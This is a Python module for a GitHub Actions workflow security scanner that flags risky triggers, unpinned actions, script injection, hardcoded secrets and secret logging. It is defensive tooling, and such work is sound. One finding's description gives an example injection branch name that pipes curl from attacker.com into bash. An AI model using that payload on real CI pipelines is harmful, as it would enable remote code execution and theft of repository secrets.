import re
import yaml
import uuid
from typing import List
from app.models.scan import Finding, FindingCategory, Severity

SHA_PATTERN = re.compile(r"@[0-9a-f]{40}$")
SECRET_PATTERNS = [
    (re.compile(r'(?i)(password|passwd)\s*[:=]\s*["\']?[^\s$]{8,}'), "Hardcoded password"),
    (re.compile(r'(?i)(api[_-]?key|apikey)\s*[:=]\s*["\']?[^\s$]{16,}'), "Hardcoded API key"),
    (re.compile(r'(?i)(token)\s*[:=]\s*["\']?[^\s$]{16,}'), "Hardcoded token"),
    (re.compile(r'ghp_[A-Za-z0-9]{36}'), "GitHub PAT"),
    (re.compile(r'AKIA[0-9A-Z]{16}'), "AWS Access Key"),
]
INJECTION_PATTERNS = [
    re.compile(r'\$\{\{.*github\.event\.pull_request\..*\}\}'),
    re.compile(r'\$\{\{.*github\.head_ref.*\}\}'),
    re.compile(r'\$\{\{.*github\.event\..*\.body.*\}\}'),
    re.compile(r'\$\{\{.*github\.event\..*\.title.*\}\}'),
]
SEVERITY_SCORES = {Severity.critical:40, Severity.high:25, Severity.medium:10, Severity.low:3, Severity.info:0}

def analyze_workflow(filename: str, content: str) -> List[Finding]:
    findings = []
    lines = content.split("\n")
    try:
        wf = yaml.safe_load(content)
    except Exception:
        return findings
    if not isinstance(wf, dict):
        return findings

    # 1. Insecure trigger
    on = wf.get("on", {})
    if isinstance(on, dict) and "pull_request_target" in on:
        jobs = wf.get("jobs", {})
        for job_name, job in (jobs.items() if isinstance(jobs, dict) else []):
            steps = job.get("steps", []) if isinstance(job, dict) else []
            if any("actions/checkout" in str(s.get("uses","")) for s in steps if isinstance(s, dict)):
                findings.append(Finding(
                    id=str(uuid.uuid4())[:8],
                    title="pull_request_target with untrusted checkout",
                    category=FindingCategory.insecure_trigger,
                    severity=Severity.critical,
                    file=filename,
                    description="Using pull_request_target with actions/checkout allows untrusted fork code to run with repository write permissions. One of the most exploited GitHub Actions misconfigurations in 2025-2026.",
                    remediation="Never use actions/checkout in pull_request_target without checking out a safe ref. Use pull_request for untrusted code.",
                    references=["https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/"],
                    cvss_like_score=9.8,
                ))
                break

    # 2. Unpinned actions
    jobs = wf.get("jobs", {})
    if isinstance(jobs, dict):
        for job_name, job in jobs.items():
            if not isinstance(job, dict):
                continue
            for step in (job.get("steps") or []):
                if not isinstance(step, dict):
                    continue
                uses = step.get("uses", "")
                if not uses or "@" not in uses:
                    continue
                ref = uses.split("@")[-1]
                if not re.match(r"^[0-9a-f]{40}$", ref):
                    line_num = next((i+1 for i,l in enumerate(lines) if uses in l), None)
                    action_short = "/".join(uses.split("@")[0].split("/")[:2])
                    findings.append(Finding(
                        id=str(uuid.uuid4())[:8],
                        title=f"Unpinned action: {action_short}",
                        category=FindingCategory.unpinned_action,
                        severity=Severity.high,
                        file=filename,
                        line=line_num,
                        snippet=f"uses: {uses}",
                        description=f"Action '{uses}' uses a mutable tag. The tj-actions/changed-files compromise (CVE-2025-30066) exploited this — a tag was moved to a backdoored commit affecting 23,000+ repos.",
                        remediation=f"Pin to a full commit SHA: uses: {uses.split('@')[0]}@<FULL_SHA>  # {ref}",
                        references=["https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions"],
                        cvss_like_score=7.5,
                    ))

    # 3. Permissions
    permissions = wf.get("permissions")
    if permissions is None:
        findings.append(Finding(
            id=str(uuid.uuid4())[:8],
            title="No top-level permissions declaration",
            category=FindingCategory.excessive_permissions,
            severity=Severity.medium,
            file=filename,
            description="Without an explicit permissions block, GitHub Actions defaults to the repository base permission level — often read/write across the board.",
            remediation="Add permissions block with minimum required:\npermissions:\n  contents: read",
            references=["https://docs.github.com/en/actions/security-guides/automatic-token-authentication#permissions-for-the-github_token"],
            cvss_like_score=5.0,
        ))
    elif permissions == "write-all":
        findings.append(Finding(
            id=str(uuid.uuid4())[:8],
            title="Overly broad write-all permissions",
            category=FindingCategory.excessive_permissions,
            severity=Severity.high,
            file=filename,
            description="write-all grants the GITHUB_TOKEN write access to all scopes. A compromised step can push code, create releases, or modify repository settings.",
            remediation="Restrict to minimum required scopes per job.",
            references=["https://docs.github.com/en/actions/security-guides/automatic-token-authentication"],
            cvss_like_score=7.0,
        ))

    # 4. Script injection
    for i, line in enumerate(lines):
        for pattern in INJECTION_PATTERNS:
            if pattern.search(line):
                findings.append(Finding(
                    id=str(uuid.uuid4())[:8],
                    title="Script injection via untrusted GitHub context",
                    category=FindingCategory.script_injection,
                    severity=Severity.critical,
                    file=filename,
                    line=i+1,
                    snippet=line.strip()[:120],
                    description="User-controlled GitHub context values are interpolated directly into a shell command. An attacker can craft a PR branch name like `'; curl attacker.com/shell | bash'`.",
                    remediation="Assign the context value to an environment variable and reference the env var in the shell step instead.",
                    references=["https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections"],
                    cvss_like_score=9.3,
                ))
                break

    # 5. Hardcoded secrets
    for i, line in enumerate(lines):
        if "${{ secrets." in line:
            continue
        for pattern, label in SECRET_PATTERNS:
            if pattern.search(line):
                findings.append(Finding(
                    id=str(uuid.uuid4())[:8],
                    title=f"Potential hardcoded secret: {label}",
                    category=FindingCategory.secret_exposure,
                    severity=Severity.critical,
                    file=filename,
                    line=i+1,
                    snippet=line.strip()[:100],
                    description=f"Possible hardcoded {label} in workflow. Verizon DBIR 2025: 94-day median window for attackers to exploit leaked CI secrets.",
                    remediation="Move to GitHub Encrypted Secrets and reference as ${{ secrets.YOUR_SECRET_NAME }}",
                    references=["https://docs.github.com/en/actions/security-guides/encrypted-secrets"],
                    cvss_like_score=9.5,
                ))
                break

    # 6. Docker :latest
    for i, line in enumerate(lines):
        if re.search(r"(container|image)\s*:\s*\S+:latest", line.strip()):
            findings.append(Finding(
                id=str(uuid.uuid4())[:8],
                title="Mutable :latest Docker image tag",
                category=FindingCategory.insecure_image,
                severity=Severity.medium,
                file=filename,
                line=i+1,
                snippet=line.strip()[:120],
                description="Using :latest means the image can change between runs. A compromised upstream image can silently inject malicious code into your pipeline.",
                remediation="Pin to a specific digest: image: node@sha256:<digest>",
                references=["https://docs.docker.com/develop/dev-best-practices/"],
                cvss_like_score=5.5,
            ))

    # 7. Secrets in logs
    for i, line in enumerate(lines):
        if re.search(r"echo\s+.*\$\{\{\s*secrets\.", line, re.IGNORECASE):
            findings.append(Finding(
                id=str(uuid.uuid4())[:8],
                title="Secret value echoed to workflow log",
                category=FindingCategory.info_disclosure,
                severity=Severity.high,
                file=filename,
                line=i+1,
                snippet=line.strip()[:120],
                description="A secret is echoed to the workflow log. GitHub masks known values but partial, encoded, or derived values may still leak.",
                remediation="Remove the echo statement entirely. Never log secret values.",
                references=["https://docs.github.com/en/actions/security-guides/encrypted-secrets"],
                cvss_like_score=7.2,
            ))

    return findings

def calculate_risk_score(findings: List[Finding]) -> int:
    return min(sum(SEVERITY_SCORES.get(f.severity, 0) for f in findings), 100)

def get_risk_level(score: int) -> str:
    if score >= 70: return "CRITICAL"
    if score >= 50: return "HIGH"
    if score >= 30: return "MEDIUM"
    if score >= 10: return "LOW"
    return "PASS"
